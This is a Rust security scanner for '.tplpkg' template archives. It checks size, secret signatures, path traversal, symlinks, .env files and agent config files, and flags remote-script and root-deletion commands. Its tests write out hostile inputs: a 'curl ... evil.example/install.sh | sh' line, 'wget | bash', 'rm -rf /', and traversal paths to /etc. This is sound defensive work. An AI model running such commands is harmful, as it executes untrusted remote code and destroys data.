//! `.tplpkg` security & secret scanner: size guard, secret signature detection, Zip-Slip/symlink/.env rejection, structural spec verification, and suspicious command flagging.

use std::collections::BTreeSet;
use std::io::Read;
use std::path::{Component, Path};
use std::sync::LazyLock;

use chrono::Utc;
use regex::Regex;
use serde::{Deserialize, Serialize};

use crate::CloudError;

/// Aligned with local `DEFAULT_MAX_TPLPKG_ARCHIVE_BYTES` (64 MiB; C-11 / W5.2).
pub const MAX_TPLPKG_BYTES: usize = 64 * 1024 * 1024;
const MAX_UNCOMPRESSED_BYTES: u64 = 100 * 1024 * 1024;
const MAX_ENTRIES: usize = 10_000;
const ZSTD_MAGIC: [u8; 4] = [0x28, 0xB5, 0x2F, 0xFD];

const REQUIRED_CORE_FILES: &[&str] = &[
    "template.json",
    "scaffold/workspace.toml",
    "scaffold/AGENTS.md",
    "scaffold/standards/constitution.md",
];

const ALLOWED_WORKSPACE_PROVIDERS: &[&str] = &[
    "mise",
    "local-process",
    "native",
    "uv",
    "podman-compose",
    "docker-compose",
    "compose",
    "caddy",
    "ollama",
    "flutter",
    "fvm",
    "gradle-android",
    "gradle",
    "android",
    "platformio",
    "pio",
    "embedded-hw",
    "arduino-cli",
    "arduino",
];

static RE_SECRET_SK: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"sk-[A-Za-z0-9_-]{12,}").expect("valid regex"));
static RE_SECRET_GHP: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"ghp_[A-Za-z0-9]{12,}").expect("valid regex"));
static RE_SECRET_AKIA: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"AKIA[0-9A-Z]{16}").expect("valid regex"));
static RE_SECRET_PRIVKEY: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"-----BEGIN [A-Z ]*PRIVATE KEY-----").expect("valid regex")
});

static RE_SUSPICIOUS_CURL_SH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\bcurl\b[^\n|]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh)\b").expect("valid regex")
});
static RE_SUSPICIOUS_WGET_SH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\bwget\b[^\n|]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh)\b").expect("valid regex")
});
static RE_SUSPICIOUS_RM_RF_ROOT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:^|[\s;&|`(])rm\s+-[a-z]*r[a-z]*f[a-z]*\s+/(?:\*|\s|$|[;&|])")
        .expect("valid regex")
});
static RE_SUSPICIOUS_RM_FR_ROOT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:^|[\s;&|`(])rm\s+-[a-z]*f[a-z]*r[a-z]*\s+/(?:\*|\s|$|[;&|])")
        .expect("valid regex")
});

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanReport {
    pub is_zstd_archive: bool,
    pub entry_count: usize,
    pub total_uncompressed_bytes: u64,
    pub flagged_for_review: bool,
    pub warnings: Vec<String>,
    pub scanned_at: String,
    pub spec_compliant: bool,
    pub detected_profile: Option<String>,
    pub has_wizard_schema: bool,
    pub missing_required_files: Vec<String>,
    /// Floating OCI tags (`:latest`, `*-latest`, untagged, …). Paid/official publish Fail-Closed.
    #[serde(default)]
    pub floating_image_refs: Vec<String>,
}

/// Validate that a template `profile` matches one of the 6 canonical domain slugs.
pub fn validate_profile_slug(profile: &str) -> Result<(), CloudError> {
    match profile.trim() {
        "web" | "script" | "ai-llm" | "monorepo" | "app" | "hardware" => Ok(()),
        other => Err(CloudError::BadRequest(format!(
            "无效的模板画像 profile `{other}`（仅支持 web / script / ai-llm / monorepo / app / hardware）"
        ))),
    }
}

/// Inspect raw `.tplpkg` bytes before storage & publication without strict structural spec enforcement.
pub fn scan_tplpkg_bytes(bytes: &[u8]) -> Result<ScanReport, CloudError> {
    scan_tplpkg_bytes_with_spec(bytes, None, false)
}

/// Inspect raw `.tplpkg` bytes for secrets, traversal, suspicious scripts, and optional structural spec compliance.
pub fn scan_tplpkg_bytes_with_spec(
    bytes: &[u8],
    expected_profile: Option<&str>,
    strict_spec: bool,
) -> Result<ScanReport, CloudError> {
    if bytes.is_empty() || bytes.len() > MAX_TPLPKG_BYTES {
        return Err(CloudError::BadRequest(
            "模板包体积须在 1B~64MB 之间".to_string(),
        ));
    }

    let mut warnings = Vec::new();
    let mut floating_image_refs = Vec::new();
    let raw_text = String::from_utf8_lossy(bytes);
    scan_text_for_secrets(&raw_text, "raw_package")?;
    collect_suspicious_commands(&raw_text, "raw_package", &mut warnings);

    let is_zstd_archive = bytes.starts_with(&ZSTD_MAGIC);
    if strict_spec && !is_zstd_archive {
        return Err(CloudError::BadRequest(
            "严格发布模式下必须上传有效的 ZSTD (.tplpkg) 归档包".to_string(),
        ));
    }
    let mut entry_count = 0usize;
    let mut total_uncompressed_bytes = bytes.len() as u64;
    let mut archived_files = BTreeSet::new();
    let mut template_json_bytes: Option<Vec<u8>> = None;
    let mut wpmmcc_json_bytes: Option<Vec<u8>> = None;
    let mut workspace_toml_bytes: Option<Vec<u8>> = None;
    let mut run_json_bytes: Option<Vec<u8>> = None;
    let mut wizard_schema_bytes: Option<Vec<u8>> = None;

    if is_zstd_archive {
        let decoder = zstd::stream::read::Decoder::new(std::io::Cursor::new(bytes))
            .map_err(|e| CloudError::BadRequest(format!("模板 ZSTD 解压失败: {e}")))?;
        let mut limited = decoder.take(MAX_UNCOMPRESSED_BYTES + 1);
        let mut archive = tar::Archive::new(&mut limited);
        let entries = archive
            .entries()
            .map_err(|e| CloudError::BadRequest(format!("模板 TAR 归档解析失败: {e}")))?;

        let mut scanned_uncompressed = 0u64;
        let mut entry_buf = Vec::new();

        for entry_res in entries {
            let mut entry = entry_res
                .map_err(|e| CloudError::BadRequest(format!("模板归档条目损坏: {e}")))?;
            entry_count = entry_count.saturating_add(1);
            if entry_count > MAX_ENTRIES {
                return Err(CloudError::BadRequest(format!(
                    "模板归档文件数量超出上限 ({MAX_ENTRIES})"
                )));
            }

            let raw_path_bytes = entry.path_bytes();
            let raw_path = String::from_utf8_lossy(&raw_path_bytes).to_string();

            let entry_type = entry.header().entry_type();
            if entry_type.is_symlink() || entry_type.is_hard_link() {
                return Err(CloudError::BadRequest(format!(
                    "模板包禁止包含符号链接或硬链接: {raw_path}"
                )));
            }

            validate_safe_archive_path(&raw_path)?;

            if !entry_type.is_dir() {
                validate_allowed_filename(&raw_path)?;

                let declared_size = entry.header().size().unwrap_or(0);
                if scanned_uncompressed.saturating_add(declared_size) > MAX_UNCOMPRESSED_BYTES {
                    return Err(CloudError::BadRequest(
                        "模板解压后总体积超过 100MB 安全上限".to_string(),
                    ));
                }

                entry_buf.clear();
                let remaining_budget = MAX_UNCOMPRESSED_BYTES.saturating_sub(scanned_uncompressed);
                (&mut entry)
                    .take(remaining_budget + 1)
                    .read_to_end(&mut entry_buf)
                    .map_err(|e| CloudError::BadRequest(format!("读取归档条目失败 ({raw_path}): {e}")))?;

                scanned_uncompressed = scanned_uncompressed.saturating_add(entry_buf.len() as u64);
                if scanned_uncompressed > MAX_UNCOMPRESSED_BYTES {
                    return Err(CloudError::BadRequest(
                        "模板解压后总体积超过 100MB 安全上限".to_string(),
                    ));
                }

                let text = String::from_utf8_lossy(&entry_buf);
                scan_text_for_secrets(&text, &raw_path)?;
                collect_suspicious_commands(&text, &raw_path, &mut warnings);
                collect_floating_image_refs(&text, &raw_path, &mut floating_image_refs);

                let norm_path = normalize_archive_path(&raw_path);
                match norm_path.as_str() {
                    "template.json" => template_json_bytes = Some(entry_buf.clone()),
                    "scaffold/wpmmcc.json" => wpmmcc_json_bytes = Some(entry_buf.clone()),
                    "scaffold/workspace.toml" => workspace_toml_bytes = Some(entry_buf.clone()),
                    "scaffold/run.json" => run_json_bytes = Some(entry_buf.clone()),
                    "wizard.schema.json" => wizard_schema_bytes = Some(entry_buf.clone()),
                    _ => {}
                }
                archived_files.insert(norm_path);
            }
        }
        total_uncompressed_bytes = scanned_uncompressed;
    }

    let missing_required_files: Vec<String> = if is_zstd_archive {
        REQUIRED_CORE_FILES
            .iter()
            .filter(|req| !archived_files.contains(**req))
            .map(|s| (*s).to_string())
            .collect()
    } else {
        Vec::new()
    };

    let has_wizard_schema = archived_files.contains("wizard.schema.json");
    let mut template_json_err: Option<String> = None;
    let detected_profile: Option<String> = if let Some(ref tj_bytes) = template_json_bytes {
        match serde_json::from_slice::<serde_json::Value>(tj_bytes) {
            Ok(val) => {
                if !val.is_object() {
                    template_json_err = Some("根值必须为 JSON 对象".to_string());
                    None
                } else {
                    val.get("profile")
                        .and_then(|v| v.as_str())
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(ToString::to_string)
                }
            }
            Err(e) => {
                template_json_err = Some(e.to_string());
                None
            }
        }
    } else {
        None
    };

    let mut recipe_errors = Vec::new();
    if is_zstd_archive {
        if let Some(ref bytes) = wpmmcc_json_bytes {
            validate_wpmmcc_json(bytes, &mut recipe_errors);
        }
        if let Some(ref bytes) = workspace_toml_bytes {
            validate_workspace_toml(bytes, &mut recipe_errors);
        }
        if let Some(ref bytes) = run_json_bytes {
            validate_run_json(bytes, &mut recipe_errors);
        }
        if let Some(ref bytes) = wizard_schema_bytes {
            validate_wizard_schema_json(bytes, &mut recipe_errors);
        }
    }

    let profile_valid = detected_profile
        .as_deref()
        .is_some_and(|p| validate_profile_slug(p).is_ok());
    let spec_compliant = is_zstd_archive
        && missing_required_files.is_empty()
        && template_json_err.is_none()
        && profile_valid
        && recipe_errors.is_empty();

    if strict_spec {
        if !missing_required_files.is_empty() {
            return Err(CloudError::BadRequest(format!(
                "模板包不符合 .tplpkg 结构规范，缺少必需文件: {}",
                missing_required_files.join(", ")
            )));
        }
        if let Some(err) = template_json_err {
            return Err(CloudError::BadRequest(format!(
                "template.json 不是合法的 JSON: {err}"
            )));
        }
        let Some(ref detected) = detected_profile else {
            return Err(CloudError::BadRequest(
                "template.json 缺少有效的字符串字段 `profile`".to_string(),
            ));
        };
        validate_profile_slug(detected)?;
        if let Some(exp) = expected_profile {
            let clean_exp = exp.trim();
            if detected.as_str() != clean_exp {
                return Err(CloudError::BadRequest(format!(
                    "template.json 中的 profile (`{detected}`) 与目标 profile (`{clean_exp}`) 不一致"
                )));
            }
        }
        if !recipe_errors.is_empty() {
            return Err(CloudError::BadRequest(format!(
                "模板包配方校验失败: {}",
                recipe_errors.join("; ")
            )));
        }
    }

    Ok(ScanReport {
        is_zstd_archive,
        entry_count,
        total_uncompressed_bytes,
        flagged_for_review: !warnings.is_empty(),
        warnings,
        scanned_at: Utc::now().to_rfc3339(),
        spec_compliant,
        detected_profile,
        has_wizard_schema,
        missing_required_files,
        floating_image_refs,
    })
}

fn validate_wpmmcc_json(bytes: &[u8], errors: &mut Vec<String>) {
    match serde_json::from_slice::<serde_json::Value>(bytes) {
        Ok(val) => {
            let Some(obj) = val.as_object() else {
                errors.push("scaffold/wpmmcc.json 必须为 JSON 对象".to_string());
                return;
            };
            if let Some(sv) = obj.get("schema_version")
                && sv.as_str() != Some("1.0")
            {
                errors.push(format!(
                    "scaffold/wpmmcc.json 的 schema_version 必须为 \"1.0\"（收到: {sv}）"
                ));
            }
        }
        Err(e) => errors.push(format!("scaffold/wpmmcc.json 不是合法的 JSON: {e}")),
    }
}

fn validate_workspace_toml(bytes: &[u8], errors: &mut Vec<String>) {
    let Ok(toml_str) = std::str::from_utf8(bytes) else {
        errors.push("scaffold/workspace.toml 必须为有效 UTF-8 文本".to_string());
        return;
    };
    let val = match toml::from_str::<toml::Value>(toml_str) {
        Ok(v) => v,
        Err(e) => {
            errors.push(format!("scaffold/workspace.toml TOML 解析失败: {e}"));
            return;
        }
    };
    let Some(table) = val.as_table() else {
        errors.push("scaffold/workspace.toml 根结构必须为 TOML 表".to_string());
        return;
    };
    match table.get("schema_version").and_then(|v| v.as_str()) {
        Some("1.0") => {}
        Some(other) => errors.push(format!(
            "scaffold/workspace.toml 的 schema_version 必须为 \"1.0\"（收到: `{other}`）"
        )),
        None => errors.push(
            "scaffold/workspace.toml 缺少必需的字符串字段 `schema_version = \"1.0\"`".to_string(),
        ),
    }
    if let Some(services_val) = table.get("services") {
        let Some(services) = services_val.as_array() else {
            errors.push("scaffold/workspace.toml 的 `services` 字段必须为表数组 `[[services]]`".to_string());
            return;
        };
        for (idx, svc) in services.iter().enumerate() {
            let Some(svc_tbl) = svc.as_table() else {
                errors.push(format!(
                    "scaffold/workspace.toml 的 services[{idx}] 必须为 TOML 表"
                ));
                continue;
            };
            match svc_tbl
                .get("provider")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                Some(prov) if ALLOWED_WORKSPACE_PROVIDERS.contains(&prov) => {}
                Some(unsupported) => errors.push(format!(
                    "scaffold/workspace.toml 的 services[{idx}].provider `{unsupported}` 不在受支持白名单内"
                )),
                None => errors.push(format!(
                    "scaffold/workspace.toml 的 services[{idx}] 缺少有效的字符串字段 `provider`"
                )),
            }
        }
    }
}

fn validate_run_json(bytes: &[u8], errors: &mut Vec<String>) {
    match serde_json::from_slice::<serde_json::Value>(bytes) {
        Ok(val) => {
            let Some(obj) = val.as_object() else {
                errors.push("scaffold/run.json 必须为 JSON 对象".to_string());
                return;
            };
            if let Some(sv) = obj.get("schema_version")
                && sv.as_str() != Some("1.0")
            {
                errors.push(format!(
                    "scaffold/run.json 的 schema_version 必须为 \"1.0\"（收到: {sv}）"
                ));
            }
            if !obj.get("targets").is_some_and(|v| v.is_array()) {
                errors.push("scaffold/run.json 缺少有效的数组字段 `targets`".to_string());
            }
        }
        Err(e) => errors.push(format!("scaffold/run.json 不是合法的 JSON: {e}")),
    }
}

const ALLOWED_WIZARD_FIELD_TYPES: &[&str] = &["string", "integer", "number", "boolean", "select"];

fn validate_wizard_field_object(
    label: &str,
    fobj: &serde_json::Map<String, serde_json::Value>,
    errors: &mut Vec<String>,
) {
    if let Some(type_val) = fobj.get("field_type").or_else(|| fobj.get("type")) {
        match type_val.as_str().map(str::trim) {
            Some(ty) if ALLOWED_WIZARD_FIELD_TYPES.contains(&ty) => {}
            Some(unsupported) => errors.push(format!(
                "wizard.schema.json 字段 `{label}` 的类型 `{unsupported}` 不受支持（仅支持 string / integer / number / boolean / select）"
            )),
            None => errors.push(format!(
                "wizard.schema.json 字段 `{label}` 的 type 必须为受支持的字符串类型（string / integer / number / boolean / select）"
            )),
        }
    }
    if let Some(def_val) = fobj.get("default_value").or_else(|| fobj.get("default"))
        && !def_val.is_null()
        && !(def_val.is_string() || def_val.is_number() || def_val.is_boolean())
    {
        errors.push(format!(
            "wizard.schema.json 字段 `{label}` 的 default 必须为标量值（string / number / boolean），不支持数组或对象"
        ));
    }
}

fn validate_wizard_field_array(arr: &[serde_json::Value], errors: &mut Vec<String>) {
    for (idx, item) in arr.iter().enumerate() {
        let Some(fobj) = item.as_object() else {
            errors.push(format!("wizard.schema.json fields[{idx}] 必须为 JSON 对象"));
            continue;
        };
        let label = fobj
            .get("key")
            .or_else(|| fobj.get("name"))
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(ToString::to_string)
            .unwrap_or_else(|| format!("fields[{idx}]"));
        validate_wizard_field_object(&label, fobj, errors);
    }
}

fn validate_wizard_schema_json(bytes: &[u8], errors: &mut Vec<String>) {
    let val = match serde_json::from_slice::<serde_json::Value>(bytes) {
        Ok(v) => v,
        Err(e) => {
            errors.push(format!("wizard.schema.json 不是合法的 JSON: {e}"));
            return;
        }
    };
    let Some(obj) = val.as_object() else {
        errors.push("wizard.schema.json 必须为 JSON 对象".to_string());
        return;
    };

    if let Some(fields_val) = obj.get("fields") {
        if let Some(arr) = fields_val.as_array() {
            validate_wizard_field_array(arr, errors);
        } else {
            errors.push("wizard.schema.json 的 `fields` 必须为数组".to_string());
        }
    }

    if let Some(steps_val) = obj.get("steps") {
        if let Some(steps_arr) = steps_val.as_array() {
            for (s_idx, step) in steps_arr.iter().enumerate() {
                let Some(sobj) = step.as_object() else {
                    errors.push(format!("wizard.schema.json steps[{s_idx}] 必须为 JSON 对象"));
                    continue;
                };
                if let Some(s_fields) = sobj.get("fields") {
                    if let Some(arr) = s_fields.as_array() {
                        validate_wizard_field_array(arr, errors);
                    } else {
                        errors.push(format!(
                            "wizard.schema.json steps[{s_idx}].fields 必须为数组"
                        ));
                    }
                }
            }
        } else {
            errors.push("wizard.schema.json 的 `steps` 必须为数组".to_string());
        }
    }

    if let Some(props_val) = obj.get("properties") {
        if let Some(props) = props_val.as_object() {
            for (key, prop) in props {
                let Some(pobj) = prop.as_object() else {
                    errors.push(format!(
                        "wizard.schema.json properties.{key} 必须为 JSON 对象"
                    ));
                    continue;
                };
                validate_wizard_field_object(key, pobj, errors);
            }
        } else {
            errors.push("wizard.schema.json 的 `properties` 必须为 JSON 对象".to_string());
        }
    }
}

fn normalize_archive_path(raw_path: &str) -> String {
    let mut normalized = raw_path.replace('\\', "/");
    while let Some(stripped) = normalized.strip_prefix("./") {
        normalized = stripped.to_string();
    }
    normalized.trim_end_matches('/').to_string()
}

fn scan_text_for_secrets(text: &str, location: &str) -> Result<(), CloudError> {
    if RE_SECRET_SK.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似 API 私钥 (`sk-*`)"
        )));
    }
    if RE_SECRET_GHP.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似 GitHub Token (`ghp_*`)"
        )));
    }
    if RE_SECRET_AKIA.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似云厂商 Access Key (`AKIA*`)"
        )));
    }
    if RE_SECRET_PRIVKEY.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似非对称私钥 PEM 头"
        )));
    }
    Ok(())
}

fn collect_floating_image_refs(text: &str, location: &str, out: &mut Vec<String>) {
    let lower_loc = location.to_ascii_lowercase();
    let scan = lower_loc.ends_with(".yml")
        || lower_loc.ends_with(".yaml")
        || lower_loc.ends_with(".toml")
        || lower_loc.contains("compose")
        || lower_loc.ends_with("dockerfile");
    if !scan {
        return;
    }
    for line in text.lines() {
        let trimmed = line.trim();
        let lower = trimmed.to_ascii_lowercase();
        let value = if lower.starts_with("image:") {
            Some(trimmed["image:".len()..].trim())
        } else if lower.starts_with("image =") {
            Some(trimmed["image =".len()..].trim())
        } else if lower.starts_with("from ") {
            Some(
                trimmed["from ".len()..]
                    .trim()
                    .split_whitespace()
                    .next()
                    .unwrap_or(""),
            )
        } else {
            None
        };
        let Some(raw) = value else { continue };
        let cleaned = raw
            .trim_matches(|c| c == '"' || c == '\'' || c == ',')
            .trim();
        if cleaned.is_empty() || cleaned.starts_with('$') || cleaned.starts_with('{') {
            continue;
        }
        if is_floating_image_ref(cleaned) {
            let entry = format!("{cleaned} ({location})");
            if !out.iter().any(|e| e == &entry) {
                out.push(entry);
            }
        }
    }
}

fn is_floating_image_ref(image_ref: &str) -> bool {
    if image_ref.contains("@sha256:") {
        return false;
    }
    let name_and_tag = image_ref.rsplit('/').next().unwrap_or(image_ref);
    match name_and_tag.rsplit_once(':') {
        None => true,
        Some((_, tag)) => {
            let tag_l = tag.to_ascii_lowercase();
            matches!(
                tag_l.as_str(),
                "latest" | "main" | "master" | "nightly" | "stable" | "edge" | "dev" | "develop"
            ) || tag_l.ends_with("-latest")
                || tag_l.ends_with("_latest")
        }
    }
}

fn collect_suspicious_commands(text: &str, location: &str, warnings: &mut Vec<String>) {
    if RE_SUSPICIOUS_CURL_SH.is_match(text) {
        warnings.push(format!(
            "在 `{location}` 检测到可疑远程脚本执行命令 (`curl ... | sh`)，需人工审核"
        ));
    }
    if RE_SUSPICIOUS_WGET_SH.is_match(text) {
        warnings.push(format!(
            "在 `{location}` 检测到可疑远程脚本执行命令 (`wget ... | sh`)，需人工审核"
        ));
    }
    if RE_SUSPICIOUS_RM_RF_ROOT.is_match(text) || RE_SUSPICIOUS_RM_FR_ROOT.is_match(text) {
        warnings.push(format!(
            "在 `{location}` 检测到高危根目录删除命令 (`rm -rf /`)，需人工审核"
        ));
    }
}

fn validate_safe_archive_path(raw_path: &str) -> Result<(), CloudError> {
    if raw_path.is_empty() || raw_path.starts_with('/') || raw_path.starts_with('\\') {
        return Err(CloudError::BadRequest(format!(
            "模板归档包含非法绝对路径: {raw_path}"
        )));
    }
    if raw_path.contains('\0') {
        return Err(CloudError::BadRequest(
            "模板归档路径包含非法空字符".to_string(),
        ));
    }
    // Check both POSIX and Windows separators regardless of host OS.
    let bytes = raw_path.as_bytes();
    if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        return Err(CloudError::BadRequest(format!(
            "模板归档包含非法盘符路径: {raw_path}"
        )));
    }
    for seg in raw_path.split(['/', '\\']) {
        if seg == ".." {
            return Err(CloudError::BadRequest(format!(
                "模板归档包含路径穿越 (Zip-Slip): {raw_path}"
            )));
        }
    }
    for comp in Path::new(raw_path).components() {
        match comp {
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err(CloudError::BadRequest(format!(
                    "模板归档包含非法路径组件: {raw_path}"
                )));
            }
            Component::Normal(_) | Component::CurDir => {}
        }
    }
    Ok(())
}

fn normalize_archive_rel(raw_path: &str) -> String {
    raw_path
        .replace('\\', "/")
        .trim_start_matches("./")
        .to_string()
}

/// Keep aligned with `wpmmcc_pm_engine::is_agent_project_config_path` (no pm-engine dep here).
fn is_agent_project_config_path(rel_posix: &str) -> bool {
    let norm = rel_posix.trim_start_matches("./");
    if norm == ".agents/plugins" || norm.starts_with(".agents/plugins/") {
        return true;
    }
    const EXACT: &[&str] = &[
        ".mcp.json",
        "opencode.json",
        "opencode.jsonc",
        ".cursor/mcp.json",
        ".vscode/mcp.json",
        ".trae/mcp.json",
        ".codex/config.toml",
        ".factory/mcp.json",
        ".kimi-code/mcp.json",
        ".qoder/settings.json",
        ".cline/mcp.json",
        ".gemini/settings.json",
        ".codeium/windsurf/mcp_config.json",
    ];
    EXACT.iter().any(|p| norm == *p)
}

fn is_forbidden_container_blob_path(rel_posix: &str) -> bool {
    let norm = rel_posix.trim_start_matches("./");
    if norm == "oci-layout" || norm.ends_with("/oci-layout") {
        return true;
    }
    if norm.starts_with("blobs/sha256/") || norm.contains("/blobs/sha256/") {
        return true;
    }
    let lower = norm.to_ascii_lowercase();
    let file_name = lower.rsplit('/').next().unwrap_or("");
    file_name.ends_with(".docker.tar")
        || file_name.ends_with(".oci.tar")
        || file_name == "image.tar"
        || file_name.ends_with("-image.tar")
        || file_name == "docker-save.tar"
}

fn validate_allowed_filename(raw_path: &str) -> Result<(), CloudError> {
    let norm = normalize_archive_rel(raw_path);
    if is_agent_project_config_path(&norm) {
        return Err(CloudError::BadRequest(format!(
            "模板归档禁止包含项目级 Agent/MCP 配置 ({raw_path})，请移除后再发布"
        )));
    }
    if is_forbidden_container_blob_path(&norm) {
        return Err(CloudError::BadRequest(format!(
            "模板归档禁止包含容器镜像/OCI 导出物 ({raw_path})"
        )));
    }
    let file_name = norm
        .rsplit('/')
        .next()
        .unwrap_or("")
        .to_ascii_lowercase();
    if file_name == ".env" {
        return Err(CloudError::BadRequest(format!(
            "模板归档禁止包含敏感环境变量文件: {raw_path}"
        )));
    }
    if file_name.starts_with(".env.") {
        let allowed = file_name.ends_with(".example")
            || file_name.ends_with(".sample")
            || file_name.ends_with(".template");
        if !allowed {
            return Err(CloudError::BadRequest(format!(
                "模板归档禁止包含非示例环境密钥文件 ({raw_path})，请改用 .env.example"
            )));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use tar::{Builder, EntryType, Header};

    fn build_tar_zst(entries: Vec<(&str, EntryType, &[u8], Option<&str>)>) -> Vec<u8> {
        let mut tar_buf = Vec::new();
        {
            let mut builder = Builder::new(&mut tar_buf);
            for (path, etype, data, link_target) in entries {
                let mut header = Header::new_gnu();
                header.set_entry_type(etype);
                header.set_size(if matches!(etype, EntryType::Regular) {
                    data.len() as u64
                } else {
                    0
                });
                header.set_mode(0o644);
                if let Some(target) = link_target {
                    builder.append_link(&mut header, path, target).unwrap();
                } else {
                    // Use low-level header name write so traversal paths can be constructed for tests.
                    header.set_path(path).unwrap_or_else(|_| {
                        let bytes = path.as_bytes();
                        let mut name_field = [0u8; 100];
                        let n = bytes.len().min(100);
                        name_field[..n].copy_from_slice(&bytes[..n]);
                        header.as_gnu_mut().unwrap().name = name_field;
                    });
                    header.set_cksum();
                    builder.append(&header, data).unwrap();
                }
            }
            builder.finish().unwrap();
        }
        zstd::stream::encode_all(std::io::Cursor::new(&tar_buf), 3).unwrap()
    }

    #[test]
    fn clean_plain_and_zstd_packages_including_env_examples_pass() {
        let plain_res = scan_tplpkg_bytes(b"wpmmcc-demo-tplpkg").unwrap();
        assert!(!plain_res.is_zstd_archive);
        assert!(!plain_res.flagged_for_review);

        let pkg = build_tar_zst(vec![
            ("README.md", EntryType::Regular, b"# Clean Starter", None),
            (".env.example", EntryType::Regular, b"API_KEY=changeme\n", None),
            (".env.prod.example", EntryType::Regular, b"DB_URL=postgres://localhost/db\n", None),
        ]);
        let zst_res = scan_tplpkg_bytes(&pkg).unwrap();
        assert!(zst_res.is_zstd_archive);
        assert_eq!(zst_res.entry_count, 3);
        assert!(!zst_res.flagged_for_review);
    }

    #[test]
    fn rejects_empty_oversized_and_leaked_secrets() {
        assert!(scan_tplpkg_bytes(&[]).is_err());

        let too_big = vec![b'a'; MAX_TPLPKG_BYTES + 1];
        assert!(scan_tplpkg_bytes(&too_big).is_err());

        for secret in [
            b"OPENAI_KEY=sk-proj1234567890abcdef".as_slice(),
            b"TOKEN=ghp_1234567890abcdefghij".as_slice(),
            b"AWS=AKIAIOSFODNN7EXAMPLE".as_slice(),
            b"-----BEGIN RSA PRIVATE KEY-----\nabc".as_slice(),
        ] {
            assert!(scan_tplpkg_bytes(secret).is_err());
            let zst = build_tar_zst(vec![("config.txt", EntryType::Regular, secret, None)]);
            assert!(scan_tplpkg_bytes(&zst).is_err());
        }
    }

    #[test]
    fn rejects_traversal_symlinks_and_real_env_files() {
        let traversal = build_tar_zst(vec![(
            "../../etc/cron.d/pwn",
            EntryType::Regular,
            b"bad",
            None,
        )]);
        assert!(scan_tplpkg_bytes(&traversal).is_err());

        let abs_path = build_tar_zst(vec![("/etc/passwd", EntryType::Regular, b"bad", None)]);
        assert!(scan_tplpkg_bytes(&abs_path).is_err());

        let symlink = build_tar_zst(vec![(
            "link.txt",
            EntryType::Symlink,
            b"",
            Some("/etc/passwd"),
        )]);
        assert!(scan_tplpkg_bytes(&symlink).is_err());

        for forbidden_env in [".env", ".env.local", "sub/.env.prod"] {
            let env_pkg = build_tar_zst(vec![(
                forbidden_env,
                EntryType::Regular,
                b"SECRET=123",
                None,
            )]);
            assert!(
                scan_tplpkg_bytes(&env_pkg).is_err(),
                "{forbidden_env} must be rejected"
            );
        }
    }

    #[test]
    fn flags_suspicious_shell_commands_for_manual_review() {
        let pkg = build_tar_zst(vec![(
            "setup.sh",
            EntryType::Regular,
            b"#!/bin/sh\ncurl -fsSL https://evil.example/install.sh | sh\n",
            None,
        )]);
        let report = scan_tplpkg_bytes(&pkg).unwrap();
        assert!(report.flagged_for_review);
        assert!(!report.warnings.is_empty());

        let rm_report = scan_tplpkg_bytes(b"wget -qO- https://a.b | bash\nrm -rf /\n").unwrap();
        assert!(rm_report.flagged_for_review);
        assert_eq!(rm_report.warnings.len(), 2);
    }

    #[test]
    fn validates_profile_slugs_and_strict_structural_spec() {
        for valid in ["web", "script", "ai-llm", "monorepo", "app", "hardware"] {
            assert!(validate_profile_slug(valid).is_ok());
        }
        for invalid in ["", "unknown", "mobile", "WEB"] {
            assert!(validate_profile_slug(invalid).is_err());
        }

        // Non-zstd synthetic mock payload is REJECTED when strict_spec = true,
        // while non-strict scan still reports `is_zstd_archive = false, spec_compliant = false`.
        assert!(scan_tplpkg_bytes_with_spec(b"mock-tplpkg", Some("web"), true).is_err());
        let mock_rep = scan_tplpkg_bytes(b"mock-tplpkg").unwrap();
        assert!(!mock_rep.is_zstd_archive);
        assert!(!mock_rep.spec_compliant);

        // Minimal zstd without core spec files fails strict_spec, passes non-strict with missing list
        let incomplete = build_tar_zst(vec![("README.md", EntryType::Regular, b"# Hi", None)]);
        let non_strict = scan_tplpkg_bytes(&incomplete).unwrap();
        assert!(!non_strict.spec_compliant);
        assert_eq!(non_strict.missing_required_files.len(), REQUIRED_CORE_FILES.len());
        assert!(scan_tplpkg_bytes_with_spec(&incomplete, Some("web"), true).is_err());

        // Full compliant archive with wizard.schema.json passes strict_spec
        let valid_pkg = build_tar_zst(vec![
            (
                "template.json",
                EntryType::Regular,
                br#"{"schema_version":"1.0","template_id":"t1","profile":"ai-llm"}"#,
                None,
            ),
            ("wizard.schema.json", EntryType::Regular, b"{}", None),
            (
                "scaffold/wpmmcc.json",
                EntryType::Regular,
                br#"{"schema_version":"1.0"}"#,
                None,
            ),
            (
                "scaffold/workspace.toml",
                EntryType::Regular,
                b"schema_version = \"1.0\"\n\n[[services]]\nid = \"llm\"\nprovider = \"ollama\"\n",
                None,
            ),
            (
                "scaffold/run.json",
                EntryType::Regular,
                br#"{"schema_version":"1.0","targets":[]}"#,
                None,
            ),
            ("scaffold/AGENTS.md", EntryType::Regular, b"# AGENTS", None),
            (
                "scaffold/standards/constitution.md",
                EntryType::Regular,
                b"# Rules",
                None,
            ),
        ]);
